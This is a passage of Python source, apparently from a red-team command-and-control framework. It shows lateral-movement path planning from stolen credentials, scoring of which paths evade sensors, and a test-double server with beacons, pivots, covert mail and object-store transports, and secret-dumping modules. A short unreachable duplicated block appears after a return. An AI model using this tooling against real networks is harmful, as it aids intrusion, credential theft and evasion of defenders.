    names the account it belongs to, and that account's material elsewhere
    names the host it opens.  Breadth first, so the answer is the shortest
    path and not the first one the map yielded.  Nothing here shows
    material -- a hop names the account, the host and the digest prefix.
    """
    owned_set = {_path_host(h) for h in owned if _path_host(h)}
    by_account: Dict[str, List[Dict[str, Any]]] = {}
    by_host: Dict[str, List[Dict[str, Any]]] = {}
    for cred in creds:
        account = _path_host(cred.get("account"))
        if not account:
            continue  # anonymous material is not a step
        edge = {
            "on_host": _path_host(cred.get("agent_id")),
            "account": account,
            "target": _path_host(cred.get("target")),
            "kind": str(cred.get("kind", "")),
            "digest": str(cred.get("digest", ""))[:12],
            "confidence": int(cred.get("confidence", 0) or 0),
            "source": str(cred.get("source", "")),
        }
        by_account.setdefault(account, []).append(edge)
        if edge["on_host"]:
            by_host.setdefault(edge["on_host"], []).append(edge)

    def successors(host: str) -> List[Dict[str, Any]]:
        out, seen = [], set()
        for edge in by_host.get(host, []):
            if edge["target"] and edge["target"] != host and edge["target"] not in seen:
                seen.add(edge["target"])
                out.append({"from": host, "via": edge["account"], "to": edge["target"],
                            "kind": edge["kind"], "digest": edge["digest"],
                            "confidence": edge["confidence"], "source": edge["source"]})
            for other in by_account.get(edge["account"], []):
                target = other["target"]
                if not target or target == host or target in seen:
                    continue
                seen.add(target)
                out.append({"from": host, "via": edge["account"], "to": target,
                            "kind": other["kind"], "digest": other["digest"],
                            "confidence": min(edge["confidence"], other["confidence"]),
                            "source": other["source"]})
        out.sort(key=lambda hop: (hop["to"], hop["via"]))
        return out

    def walk(goal: str) -> Optional[Dict[str, Any]]:
        """Breadth first from every owned host, bounded to four hops."""
        if goal in owned_set:
            return {"from": goal, "to": goal, "hops": [], "length": 0,
                    "confidence": 100, "accounts": [],
                    "note": f"{goal} is already owned: there is no path to walk"}
        visited = {host: 0 for host in owned_set}
        queue = [{"host": host, "hops": [], "conf": 100, "accounts": []}
                 for host in sorted(owned_set)]
        best = None
        for depth in range(max_hops):
            nxt = []
            for current in queue:
                for hop in successors(current["host"]):
                    if hop["to"] in visited and visited[hop["to"]] <= depth + 1:
                        continue
                    visited[hop["to"]] = depth + 1
                    hops = current["hops"] + [hop]
                    conf = min(current["conf"], hop["confidence"])
                    accounts = current["accounts"] + [hop["via"]]
                    child = {"host": hop["to"], "hops": hops, "conf": conf,
                             "accounts": accounts}
                    if hop["to"] == goal:
                        if best is None or conf > best["conf"]:
                            best = child
                        continue
                    nxt.append(child)
            if best is not None:
                break
            queue = nxt
        if best is None:
            return None
        accounts = []
        for account in best["accounts"]:
            if account not in accounts:
                accounts.append(account)
        return {"from": best["hops"][0]["from"], "to": goal, "hops": best["hops"],
                "length": len(best["hops"]), "confidence": best["conf"],
                "accounts": accounts,
                "note": _path_note(goal, best["hops"], best["conf"])}

    if goal:
        return {"goal": goal, "reachable": walk(goal) is not None,
                "path": walk(goal) or {}}

    # every host the engagement could reach, nearest first
    targets = set()
    for account, edges in by_account.items():
        for edge in edges:
            targets.add(edge["target"])
            targets.update(e["target"] for e in edges)
    targets.update(by_host)
    targets.discard("")
    paths = []
    for target in sorted(targets - owned_set):
        path = walk(target)
        if path is not None:
            paths.append(path)
    paths.sort(key=lambda row: (row["length"], -row["confidence"], row["to"]))
    return {"paths": paths, "count": len(paths)}


def _path_note(goal: str, hops, confidence: int) -> str:
    if not hops:
        return f"{goal} is already owned"
    how = "one hop away" if len(hops) == 1 else f"{len(hops)} hops away"
    chain = " -> ".join(f"{hop['via']}@{hop['to']}" for hop in hops)
    return (f"{goal} is {how}: {chain}; the weakest record on the way is "
            f"{confidence}% sure.  This is a plan and not a promise: whether the "
            "authentication succeeds is a question only the host can answer.")


def _exposure(owned, creds, sensors) -> Dict[str, Any]:
    """The reach and the coverage joined: where it could go, and what of it
    anybody would see.  The judgement is not made here -- the reach comes
    from `_killpath` and the verdicts from the same rule `dwell.coverage`
    uses, and this only says which stage a hop crosses."""
    reach = _killpath(owned, creds)["paths"]
    sensor_set = {str(s) for s in sensors if str(s)}
    rows = []
    blind_all = []
    for path in reach:
        steps, worst, blind = [], 2, []
        for hop in path["hops"]:
            stage = "access"  # a hop is getting in somewhere
            needed = DWELL_SENSORS.get(stage) or []
            live = [s for s in needed if s in sensor_set]
            if not live:
                verdict, earliest = "blind", ""
            elif live[0] == needed[0]:
                verdict, earliest = "seen", needed[0]
            else:
                verdict, earliest = "late", live[0]
            steps.append({**hop, "stage": stage, "verdict": verdict,
                          "earliest_live": earliest})
            worst = min(worst, {"blind": 0, "late": 1, "seen": 2}[verdict])
            if verdict == "blind" and stage not in blind:
                blind.append(stage)
                if stage not in blind_all:
                    blind_all.append(stage)
        word = {0: "blind", 1: "late", 2: "seen"}[worst]
        rows.append({"from": path["from"], "to": path["to"], "length": path["length"],
                     "confidence": path["confidence"], "steps": steps,
                     "verdict": word, "blind_stages": blind,
                     "accounts": path["accounts"],
                     "note": _exposure_note(path["to"], path["length"], word)})
    rank = {"blind": 0, "late": 1, "seen": 2}
    rows.sort(key=lambda row: (rank[row["verdict"]], row["length"], row["to"]))
    counts = {word: sum(1 for row in rows if row["verdict"] == word)
              for word in ("blind", "late", "seen")}
    return {"paths": rows, "count": len(rows), "silent": counts["blind"],
            "late": counts["late"], "visible": counts["seen"],
            "blind_stages": blind_all, "owned": sorted({_path_host(h) for h in owned}),
            "note": _exposure_note_summary(rows, counts, blind_all)}


def _exposure_note(host: str, hops: int, verdict: str) -> str:
    how = "one hop away" if hops == 1 else f"{hops} hops away"
    what = {"blind": "the way there is dark",
            "late": "the way there shows up only afterwards",
            "seen": "the way there would be seen"}[verdict]
    return f"{host} is {how} and {what}"


def _exposure_note_summary(rows, counts, blind) -> str:
    if not rows:
        return "nothing is reachable: there is no path for the sensors to miss"
    if counts["blind"] == 0 and counts["late"] == 0:
        return (f"{len(rows)} host(s) reachable, and every path to them would be "
                "seen as it happens.")
    if counts["blind"]:
        note = (f"{len(rows)} host(s) reachable, and {counts['blind']} of them would "
                "be walked without a single sensor firing")
    else:
        return (f"{len(rows)} host(s) reachable, and every one of them would show up "
                "only after the fact.")
    if blind:
        note += f": no host on this fleet collects {', '.join(blind)}"
    return note + "."


def _dwell_rank(stage: str) -> int:
    return DWELL_ORDER.index(stage) if stage in DWELL_ORDER else len(DWELL_ORDER)


class MockServer:
    """Minimal threaded umbra/v1 server used for tests and local development."""

    def __init__(
        self,
        agent_psk: bytes,
        operators: Dict[str, bytes],
        host: str = "127.0.0.1",
        port: int = 0,
        rekey_after: Optional[int] = None,
        roles: Optional[Dict[str, str]] = None,
        tls_cert: str = "",
        tls_key: str = "",
        tls_client_ca: str = "",
        tls_client_cn: str = "",
        tls_client_spki: str = "",
        websocket: bool = False,
        alerts: Optional[List[Dict[str, Any]]] = None,
        pivot_deny: Optional[List[str]] = None,
        agent_keys: Optional[Dict[str, bytes]] = None,
    ) -> None:
        self.agent_psk = decode_psk_bytes(agent_psk)
        # The keys that are bound to one agent id: a beacon that proves
        # such a key may not claim another name.
        self.agent_keys = dict(agent_keys or {})
        self.operators = dict(operators)
        # Roles mirror server/internal/rbac: everything defaults to admin so
        # existing tests keep working, and `roles=` narrows a specific console.
        self.roles = {name: (roles or {}).get(name, "admin") for name in self.operators}
        # The runtime keyring, mirrored from server/internal/keyring: the
        # previous credential keeps working for the overlap after a rotation,
        # so a console that was closed is not locked out.
        self.previous_agent_psk: Optional[bytes] = None
        self.previous_agent_until = 0.0
        self.previous_operators: Dict[str, tuple] = {}
        self.token_scopes: Dict[str, List[str]] = {}
        self.token_expires: Dict[str, float] = {}
        self.token_last_used: Dict[str, float] = {}
        self.token_rotated: Dict[str, float] = {}
        self.key_overlap = 1800.0
        # Test hook: force a key rotation once a session has sent this many
        # frames in either direction (real servers use REKEY_AFTER).
        self.rekey_after = rekey_after
        self.host = host
        self.port = port
        # The mutual TLS listener of the Go server, mirrored here so the
        # operator console can be tested against a real certificate.
        self.tls_cert = tls_cert
        self.tls_key = tls_key
        self.tls_client_ca = tls_client_ca
        # The pins on the client certificate, mirrored from
        # server/internal/mtls: the name it has to carry and the public key
        # it has to hold.  A certificate that is signed by the client CA
        # but carries another key is refused.
        self.tls_client_cn = tls_client_cn
        self.tls_client_spki = [
            part.strip().lower()
            for part in tls_client_spki.split(",")
            if part.strip()
        ]
        self._tls_ctx: Optional[ssl.SSLContext] = None
        # The WebSocket transport: the same protocol, but every frame travels
        # in a binary WebSocket frame.
        self.websocket = websocket
        self._sock: Optional[socket.socket] = None
        # The batch transports have listeners of their own: the mail
        # transport needs an SMTP and a POP3 port, the object transport
        # needs an HTTP port.
        self._mail_sock: Optional[socket.socket] = None
        self._pop3_sock: Optional[socket.socket] = None
        self._s3_sock: Optional[socket.socket] = None
        self.mail_addr = ""
        self.pop3_addr = ""
        self.s3_addr = ""
        # The mailbox of every agent of the mail transport.
        self.mailboxes: Dict[str, List[bytes]] = {}
        # The objects of the buckets of the object transport.
        self.objects: Dict[str, Dict[str, bytes]] = {}
        # The sessions of the agents that talk a batch transport: they have
        # no connection to keep the session in.
        self.batch_sessions: Dict[str, Dict[str, Any]] = {}
        self._stop = threading.Event()
        self._threads: List[threading.Thread] = []
        self._lock = threading.Lock()
        self.agents: Dict[str, Dict[str, Any]] = {}
        self.tasks: Dict[str, Dict[str, Any]] = {}
        # The multi-stage tasks that are still running, and the alert rules
        # the server watches the event stream with.
        self.chains: Dict[str, Dict[str, Any]] = {}
        self.alerts: List[Dict[str, Any]] = list(alerts or [])
        self._alert_fired: Dict[str, float] = {}
        # The workflow layer: named sequences of steps and the runs that
        # came out of them.
        self.workflows: Dict[str, Dict[str, Any]] = {}
        self.workflow_runs: Dict[str, Dict[str, Any]] = {}
        self._workflow_seq = 0
        # The queue: the quiet window, the breakers of the hosts and the
        # tasks that keep failing.
        self.quiet = False
        # The holds: an operator's hand on one queue, and the freeze: the
        # lock of the whole engagement while an incident is understood.
        self.holds: Dict[str, Dict[str, Any]] = {}
        # The keys a console submits with, and the task each produced.
        self.idem_keys: Dict[str, Tuple[str, float]] = {}
        # The last step a second factor was spent on, per operator.
        self.otp_used: Dict[str, int] = {}
        self.frozen: Optional[Dict[str, Any]] = None
        self.freeze_refused = 0
        self.freeze_last = ""
        self.freeze_thawed_by = ""
        self.delivery_log: List[List[str]] = []
        self.quiet_until = 0
        self.breakers: Dict[str, int] = {}
        # The journal of the recent events: a console that was not
        # watching asks for the ones it missed.
        self.events: List[Dict[str, Any]] = []
        self._event_seq = 0
        # The interactive sessions that are open, per agent.
        self.open_sessions: Dict[str, Dict[str, Any]] = {}
        # Mirrors the Go server's audit trail: one entry per operator RPC.
        self.audit_entries: List[Dict[str, Any]] = []
        # The tip of the chain of the ledger.
        self._audit_head_value = ""
        self.chat: List[Dict[str, Any]] = []
        self.schedules: Dict[str, Dict[str, Any]] = {}
        # Named subscriber queues, so a directed event can be addressed to one
        # console (the Go hub filters on the operator name the same way).
        self.subscribers: List[Tuple[str, "queue.Queue[Dict[str, Any]]"]] = []
        # Presence per operator identity: which agent they are looking at and
        # when they last did anything.
        self.op_sessions: Dict[str, Dict[str, Any]] = {}
        # task ids cancelled after delivery; the next check-in carries one
        # TASK_CANCEL frame each, before TASK_BATCH (same order as the server).
        self.pending_cancels: Dict[str, List[str]] = {}
        # Callback sessions: agent id -> session.  A session is opened by the
        # agent (it dials back), the server only asks for one.
        self.tunnel_sessions: Dict[str, TunnelSession] = {}
        self.pending_tunnels: Dict[str, Tuple[str, threading.Event]] = {}
        # Open pivots: tunnel id -> description.
        self.pivots: Dict[str, Dict[str, Any]] = {}
        # The claims of the engagement, the clients of the proxy and the
        # log of the connections: the same three things the Go server keeps.
        self.pivot_claims: Dict[str, List[str]] = {}
        self.pivot_clients: Dict[str, Dict[str, Any]] = {}
        self.pivot_connections: List[Dict[str, Any]] = []
        # The targets the proxy refuses, the same list the Go server reads
        # from "pivot_deny" in the configuration.
        self.pivot_deny: List[str] = list(pivot_deny or [])
        # The layer-3 tunnel: agent id -> peer record.
        self.vpn_peers: Dict[str, Dict[str, Any]] = {}
        # The layer-3 tunnel: the same handshake and the same keys as the
        # Go server and the Rust beacon.
        self.vpn = vpn_transport.VpnServer(
            "10.77.0.0/24",
            agent_keys=(agent_psk,),
            operator_keys=tuple(operators.values()),
        )
        # The route of every agent the operator gave one: the transport it
        # speaks, the order it may fall back in and the front domain.
        self.routes: Dict[str, Dict[str, Any]] = {}
        # The extension store.  The test double keeps the blobs in memory; the
        # Go server keeps them on disk and verifies their signature.
        self.armory: Dict[str, Dict[str, Any]] = {}
        # The server-side file store.  Like the armory, the test double keeps
        # the blobs in memory; the Go server writes them under their digest.
        self.artifacts: Dict[str, Dict[str, Any]] = {}
        self.artifact_policy: Dict[str, int] = {"max_age_days": 0, "max_total_bytes": 0}
        # The chunked uploads that have not been closed yet.
        self.artifact_uploads: Dict[str, bytearray] = {}
        # The command namespace: saved commands the team shares.
        self.aliases: Dict[str, Dict[str, Any]] = {}
        # The catalogue of the indicators the team hunts with.  The Go
        # server keeps it on the disk next to the state file; the test
        # double keeps it in memory, because the tests need to see it.
        self.hunt_indicators: Dict[str, Dict[str, Any]] = {}
        self._hunt_seq = 0
        # The evidence files of the engagement: the cases and the chain of
        # custody of every one of them.
        self.cases: Dict[str, Dict[str, Any]] = {}
        self._case_seq = 0
        # The two-person rule: the requests of the team that wait for a
        # second pair of eyes.  The operator who asked for an operation
        # cannot decide it, and a request that nobody decides goes
        # stale.
        self.approvals: Dict[str, Dict[str, Any]] = {}
        self._approval_seq = 0
        # The tripwires of the engagement: the canaries the team planted
        # on the hosts, and the verdict of the last look.
        self.canaries: Dict[str, Dict[str, Any]] = {}
        self._canary_seq = 0
        # The second factor of the operator: the secrets of the codes
        # that are asked for when a console connects.  The test double
        # keeps them in the clear, because the tests need to see them.
        self.otp_secrets: Dict[str, Dict[str, Any]] = {}
        # The baseline of the engagement: the paths the team watches
        # and what was last seen of them.
        self.baseline: Dict[str, Dict[str, Any]] = {}
        self._baseline_seq = 0
        # The notes of the team about the hosts: the lines of words
        # that travel with the dossier of a host.
        self.notes: Dict[str, Dict[str, Any]] = {}
        self._note_seq = 0
        # The wires to the outside world: the URLs the events are
        # posted to, the kinds they carry and the secrets that sign
        # the posts.  The delivery book tells how each post went.
        self.hooks: Dict[str, Dict[str, Any]] = {}
        self._hook_seq = 0
        self.hook_deliveries: List[Dict[str, Any]] = []
        # The rhythm of the beacons: the moments the check-ins arrived,
        # kept as moments and not as bytes.
        self.rhythms: Dict[str, List[float]] = {}
        # The timeline of the engagement: every task is a moment, and every
        # moment belongs to a stage.  Moments, never payloads.
        self.dwell: Dict[str, List[Dict[str, Any]]] = {}
        # The watches of the silences: the promises to say the word
        # when a host has been quiet for too long.
        self.silences: Dict[str, Dict[str, Any]] = {}
        self._silence_seq = 0
        # The ledger of who asked: every task queued remembers the
        # console that submitted it and the shelf it came from, so the
        # operator who asks "whose work is this?" reads the answer.
        # Bounded to the last 256 lines — the ledger of the queue is
        # not the audit trail, which has its own home.
        self.task_ledger: List[Dict[str, Any]] = []
        self._ledger_seq = 0
        # The shelf of the welcome packs: the first five minutes of a
        # new host, written down once, and fired the moment the host
        # first calls home.
        self.onboards: Dict[str, Dict[str, Any]] = {}
        self._onboard_seq = 0
        # which packs fired on which host, and when: the "once" and the
        # cooldown live in the memory, like the Go registry's fired map.
        self.onboard_fired: Dict[str, Dict[str, float]] = {}
        # The sorting hat: the rules that fit a tag on the head of a
        # host the moment it first calls home, and the memory of who
        # was coloured.
        self.tagrules: Dict[str, Dict[str, Any]] = {}
        self._tagrule_seq = 0
        self.tagrule_fired: Dict[str, set] = {}
        # The credential vault of the engagement.  The Go server keeps the
        # values encrypted when a key is configured; the test double keeps
        # them in the clear, because the tests need to see them.
        self.credentials: List[Dict[str, Any]] = []
        self._install_default_armory()
        self._install_default_aliases()
        self.sleep = 5
        self.jitter = 20

    def _install_default_armory(self) -> None:
        """Register the modules the test double knows about.

        Every module carries a full manifest: the magic, the ABI number, the
        argument schema, the output schema and the capabilities it needs from
        the host.  The server refuses to push a module to an agent that lacks
        one of them, and the test double does the same, so the two agree on
        what a module is allowed to do.
        """
        modules = (
            {
                "name": "whoami",
                "version": "1.2.0",
                "description": "print the token of the current user",
                "format": "coff",
                "caps": ["shell"],
                "args": [
                    {"name": "domain", "type": "string", "required": False,
                     "help": "the domain to report"},
                ],
                "output": {"type": "text", "description": "the account name"},
                "requires": [],
            },
            {
                "name": "lsecrets",
                "version": "1.0.0",
                "description": "list the secrets of the machine",
                "format": "coff",
                "caps": [],
                "args": [],
                "output": {"type": "json", "description": "the secrets found"},
                "requires": [],
            },
            {
                "name": "dump-secrets",
                "version": "2.0.0",
                "description": "dump the secrets, with the reader it needs",
                "format": "coff",
                "caps": ["shell"],
                "args": [
                    {"name": "path", "type": "string", "required": True,
                     "help": "where to look"},
                ],
                "output": {"type": "json", "description": "the secrets found"},
                "requires": ["lsecrets"],
            },
            {
                "name": "wmi-probe",
                "version": "1.0.0",
                "description": "ask the host about its own instruments",
                "format": "coff",
                # The test double does not have this capability, so the
                # server must refuse to push the module to it.
                "caps": ["wmi.instrument"],
                "args": [],
                "output": {"type": "text", "description": "the instruments"},
                "requires": [],
            },
        )
        for module in modules:
            blob = f"UMBRA-MODULE:{module['name']}".encode()
            entry = dict(module)
            entry["magic"] = MODULE_MAGIC
            entry["abi"] = MODULE_ABI
            entry["sha256"] = hashlib.sha256(blob).hexdigest()
            entry["size"] = len(blob)
            entry["data"] = blob
            self.armory[module["name"]] = entry

    def agent_caps(self, agent_id: str) -> List[str]:
        """The capabilities an agent advertised in its handshake.

        An agent that says nothing is allowed everything: the list did not
        exist before a certain version of the framework, and refusing every
        module on such an agent would break every old beacon at once.
        """
        with self._lock:
            record = self.agents.get(agent_id) or {}
        return list(record.get("caps") or [])

    def _install_default_aliases(self) -> None:
        """Register the saved commands the test double knows about."""
        self.aliases["whoami"] = {
            "name": "whoami",
            "kind": "ext",
            "extension": "whoami",
            "args": {},
            "args_spec": ["domain"],
            "description": "who am i, with the token of the current user",
            "by": "mock",
            "created": _now(),
        }
        self.aliases["ls"] = {
            "name": "ls",
            "kind": "ls",
            "extension": "",
            "args": {"path": "."},
            "args_spec": ["path"],
            "description": "list a directory",
            "by": "mock",
            "created": _now(),
        }
        # The built-in templates of the real server, so a console that works
        # against the test double works against the team server.
        for name, kind, args, spec, description in (
            ("hostname", "exec", {"cmd": "hostname"}, [], "the name of the host"),
            ("system", "sysinfo", {}, [], "the system information of the host"),
            ("processes", "ps", {}, [], "the running processes"),
            ("network", "netinfo", {}, [], "the interfaces, the routes and the neighbours"),
            ("screenshot", "screenshot", {}, [], "a picture of the desktop"),
            ("listening", "exec",
             {"cmd": "ss -tulpn 2>/dev/null || netstat -anb 2>/dev/null"}, [],
             "the listening sockets"),
            ("routes", "exec",
             {"cmd": "ip route 2>/dev/null || route print 2>/dev/null"}, [],
             "the routing table"),
            ("services", "exec",
             {"cmd": "systemctl list-units --type=service --state=running 2>/dev/null"},
             [], "the running services"),
            ("triage", "triage", {}, ["path"],
             "the hash, the entropy and the file type of a file"),
            ("find", "find", {}, ["name", "path", "content"],
             "a search by name or by content"),
        ):
            self.aliases[name] = {
                "name": name,
                "kind": kind,
                "extension": "",
                "args": dict(args),
                "args_spec": list(spec),
                "description": description,
                "by": "mock",
                "created": _now(),
            }

    # -- lifecycle -------------------------------------------------------
    def start(self) -> Tuple[str, int]:
        if self.tls_cert and self.tls_key:
            self._tls_ctx = self._build_tls_context()
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self.host, self.port))
        self._sock.listen(32)
        self._sock.settimeout(0.2)
        self.host, self.port = self._sock.getsockname()
        ticker = threading.Thread(target=self._schedule_loop, name="mock-schedule", daemon=True)
        ticker.start()
        self._threads.append(ticker)

        t = threading.Thread(target=self._accept_loop, name="mock-accept", daemon=True)
        t.start()
        self._threads.append(t)

        # The layer-3 tunnel: a socket of its own, so it keeps working
        # when the beaconing channel is blocked.
        self.vpn.start()

        # The mail transport: the SMTP listener and the POP3 listener.
        self._mail_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._mail_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._mail_sock.bind((self.host, 0))
        self._mail_sock.listen(16)
        self._mail_sock.settimeout(0.2)
        mail_host, mail_port = self._mail_sock.getsockname()
        self.mail_addr = f"{mail_host}:{mail_port}"
        mail = threading.Thread(target=self._accept_mail, name="mock-mail", daemon=True)
        mail.start()
        self._threads.append(mail)

        self._pop3_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._pop3_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._pop3_sock.bind((self.host, 0))
        self._pop3_sock.listen(16)
        self._pop3_sock.settimeout(0.2)
        pop3_host, pop3_port = self._pop3_sock.getsockname()
        self.pop3_addr = f"{pop3_host}:{pop3_port}"
        pop3 = threading.Thread(target=self._accept_pop3, name="mock-pop3", daemon=True)
        pop3.start()
        self._threads.append(pop3)

        # The object transport: one HTTP listener for both buckets.
        self._s3_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._s3_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._s3_sock.bind((self.host, 0))
        self._s3_sock.listen(16)
        self._s3_sock.settimeout(0.2)
        s3_host, s3_port = self._s3_sock.getsockname()
        self.s3_addr = f"{s3_host}:{s3_port}"
        objects = threading.Thread(target=self._accept_objects, name="mock-s3", daemon=True)
        objects.start()
        self._threads.append(objects)
        return self.host, self.port

    def stop(self) -> None:
        self._stop.set()
        self.vpn.stop()
        for sock in (self._sock, self._mail_sock, self._pop3_sock, self._s3_sock):
            if not sock:
                continue
            try:
                sock.close()
            except OSError:
                pass
        for t in self._threads:
            t.join(timeout=1.0)

    def __enter__(self) -> "MockServer":
        self.start()
        return self

    def __exit__(self, *exc: Any) -> None:
        self.stop()

    @property
    def address(self) -> str:
        return f"{self.host}:{self.port}"

    # -- accept / dispatch ----------------------------------------------
    def _build_tls_context(self) -> ssl.SSLContext:
        """Build the server side of the mutual TLS listener.

        The Go server requires a client certificate when a client CA is
        configured; the test double does the same, so a console that works
        here works there.
        """
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.minimum_version = ssl.TLSVersion.TLSv1_3
        ctx.load_cert_chain(self.tls_cert, self.tls_key)
        if self.tls_client_ca:
            ctx.load_verify_locations(self.tls_client_ca)
            ctx.verify_mode = ssl.CERT_REQUIRED
        return ctx

    def _client_certificate_is_welcome(self, conn: ssl.SSLSocket) -> bool:
        """Whether the client certificate is the one the operator pinned.

        The chain is proved by the TLS stack; this says which certificate
        of that chain is welcome.  The comparison of the pin is constant
        time, because the moment a peer is refused says something about
        the pin.
        """
        if not self.tls_client_cn and not self.tls_client_spki:
            return True
        try:
            der = conn.getpeercert(binary_form=True)
        except (OSError, ValueError):
            return False
        if not der:
            return False
        try:
            from cryptography import x509
            from cryptography.hazmat.primitives import serialization
        except ImportError:  # pragma: no cover - the package is required
            return True
        try:
            cert = x509.load_der_x509_certificate(der)
        except ValueError:
            return False
        if self.tls_client_cn:
            names = [attr.value for attr in cert.subject]
            if self.tls_client_cn not in names:
                return False
        if self.tls_client_spki:
            key = cert.public_key().public_bytes(
                encoding=serialization.Encoding.DER,
                format=serialization.PublicFormat.SubjectPublicKeyInfo,
            )
            digest = hashlib.sha256(key).hexdigest()
            matched = False
            for pin in self.tls_client_spki:
                if hmac.compare_digest(digest, pin):
                    matched = True
            if not matched:
                return False
        return True

    def _accept_loop(self) -> None:
        assert self._sock is not None
        while not self._stop.is_set():
            try:
                conn, addr = self._sock.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            if self._tls_ctx is not None:
                try:
                    # The handshake gets its own budget: a peer that opens a
                    # connection and says nothing must not hold the listener.
                    conn.settimeout(15)
                    conn = self._tls_ctx.wrap_socket(conn, server_side=True)
                except (ssl.SSLError, OSError):
                    # A peer that fails the TLS handshake is not a session.
                    try:
                        conn.close()
                    except OSError:
                        pass
                    continue
                if not self._client_certificate_is_welcome(conn):
                    # The certificate is signed by the client CA but it
                    # is not the certificate the operator pinned.
                    try:
                        conn.close()
                    except OSError:
                        pass
                    continue
            t = threading.Thread(target=self._serve, args=(conn, addr), daemon=True)
            t.start()
            self._threads.append(t)

    # -- the batch transports --------------------------------------------

    def _accept_mail(self) -> None:
        """Wait for the mail and the mailbox connections."""
        assert self._mail_sock is not None
        while not self._stop.is_set():
            try:
                conn, addr = self._mail_sock.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            t = threading.Thread(target=self._serve_mail, args=(conn, addr), daemon=True)
            t.start()
            self._threads.append(t)

    def _accept_pop3(self) -> None:
        """Wait for the mailbox connections."""
        assert self._pop3_sock is not None
        while not self._stop.is_set():
            try:
                conn, addr = self._pop3_sock.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            t = threading.Thread(target=self._serve_pop3_conn, args=(conn,), daemon=True)
            t.start()
            self._threads.append(t)

    def _serve_pop3_conn(self, conn: socket.socket) -> None:
        """One mailbox session."""
        try:
            conn.settimeout(60)
            self._serve_pop3(conn, conn.makefile("rb"))
        except (OSError, ValueError):
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _accept_objects(self) -> None:
        """Wait for the object store requests."""
        assert self._s3_sock is not None
        while not self._stop.is_set():
            try:
                conn, addr = self._s3_sock.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            t = threading.Thread(target=self._serve_object, args=(conn, addr), daemon=True)
            t.start()
            self._threads.append(t)

    def _mail_secret(self, agent_id: str) -> str:
        """The password of an agent on the mail and the object transport."""
        return batch_transports.agent_secret(self.agent_psk, agent_id)

        try:
            conn.settimeout(60)
            self._serve_smtp(conn, conn.makefile("rb"))
        except (OSError, ValueError):
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass
    def _serve_mail(self, conn: socket.socket, addr: Tuple[str, int]) -> None:
        """One session of the mail transport.

        The first line of a POP3 session says which mailbox the client
        wants; an SMTP session is the other way round.  The port tells the
        two apart, and the client is the one that opens the connection.
        """
        try:
            conn.settimeout(60)
            self._serve_smtp(conn, conn.makefile("rb"))
        except (OSError, ValueError):
            pass
        finally:
            try:
                conn.close()
            except OSError:
                pass

    def _serve_smtp(self, conn: socket.socket, reader: Any) -> None:
        """One SMTP session: the beacon mails its frames in."""
        conn.sendall(b"220 umbra.local ESMTP umbra\r\n")
        agent_id = ""
        while not self._stop.is_set():
            line = reader.readline()
            if not line:
                return
            text = line.decode("latin-1").strip()
            verb = text.split(" ", 1)[0].upper()
            if verb == "EHLO":
                conn.sendall(b"250-umbra.local greets the beacon\r\n")
                conn.sendall(b"250-AUTH PLAIN\r\n")
                conn.sendall(b"250 8BITMIME\r\n")
            elif verb == "HELO":
                conn.sendall(b"250 umbra.local\r\n")
            elif verb == "AUTH":
                payload = text.split(" ", 2)[2].strip() if len(text.split(" ", 2)) > 2 else ""
                if not payload:
                    conn.sendall(b"334 \r\n")
                    challenge = reader.readline()
                    payload = challenge.decode("latin-1").strip() if challenge else ""
                name = self._check_auth(payload)
                if name is None:
                    conn.sendall(b"535 authentication failed\r\n")
                    continue
                agent_id = name
                conn.sendall(f"235 authenticated as {agent_id}\r\n".encode())
            elif verb in ("MAIL", "RCPT"):
                conn.sendall(b"250 ok\r\n")
            elif verb == "DATA":
                if not agent_id:
                    conn.sendall(b"530 authentication required\r\n")
                    continue
                conn.sendall(b"354 end the data with <CRLF>.<CRLF>\r\n")
                body = self._read_dot_stuffed(reader)
                try:
                    frames = batch_transports.decode_body(
                        batch_transports.split_message(body)
                    )
                except Exception:
                    conn.sendall(b"554 the body is not a frame batch\r\n")
                    continue
                answer = self.handle_batch(agent_id, "smtp", frames)
                if answer:
                    with self._lock:
                        self.mailboxes.setdefault(agent_id, []).append(answer)
                conn.sendall(b"250 message accepted\r\n")
            elif verb in ("RSET", "NOOP"):
                conn.sendall(b"250 ok\r\n")
            elif verb == "QUIT":
                conn.sendall(b"221 bye\r\n")
                return
            else:
                conn.sendall(b"502 command not implemented\r\n")

    def _check_auth(self, payload: str) -> Optional[str]:
        """Check the AUTH PLAIN payload of a session."""
        try:
            raw = base64.b64decode(payload.strip())
        except Exception:
            return None
        parts = raw.split(b"\x00")
        if len(parts) != 3:
            return None
        user = parts[1].decode("latin-1", "replace")
        password = parts[2].decode("latin-1", "replace")
        if not user or not hmac.compare_digest(self._mail_secret(user), password):
            return None
        return user

    def _read_dot_stuffed(self, reader: Any) -> bytes:
        """Read the body of a mail: it ends with a line that holds a dot."""
        body = bytearray()
        while True:
            line = reader.readline()
            if not line:
                return bytes(body)
            text = line.rstrip(b"\r\n")
            if text == b".":
                return bytes(body)
            if text.startswith(b".."):
                text = text[1:]
            body += text + b"\r\n"

    def _serve_pop3(self, conn: socket.socket, reader: Any) -> None:
        """One POP3 session: the beacon picks its answer up."""
        conn.sendall(b"+OK umbra POP3 ready\r\n")
        agent_id = ""
        authed = False
        deleted: List[int] = []
        while not self._stop.is_set():
            line = reader.readline()
            if not line:
                return
            text = line.decode("latin-1").strip()
            verb = text.split(" ", 1)[0].upper()
            argument = text[len(verb) :].strip()
            if verb == "USER":
                agent_id = argument
                conn.sendall(b"+OK send the password\r\n")
            elif verb == "PASS":
                if not agent_id or not hmac.compare_digest(
                    self._mail_secret(agent_id), argument
                ):
                    agent_id = ""
                    conn.sendall(b"-ERR authentication failed\r\n")
                    continue
                authed = True
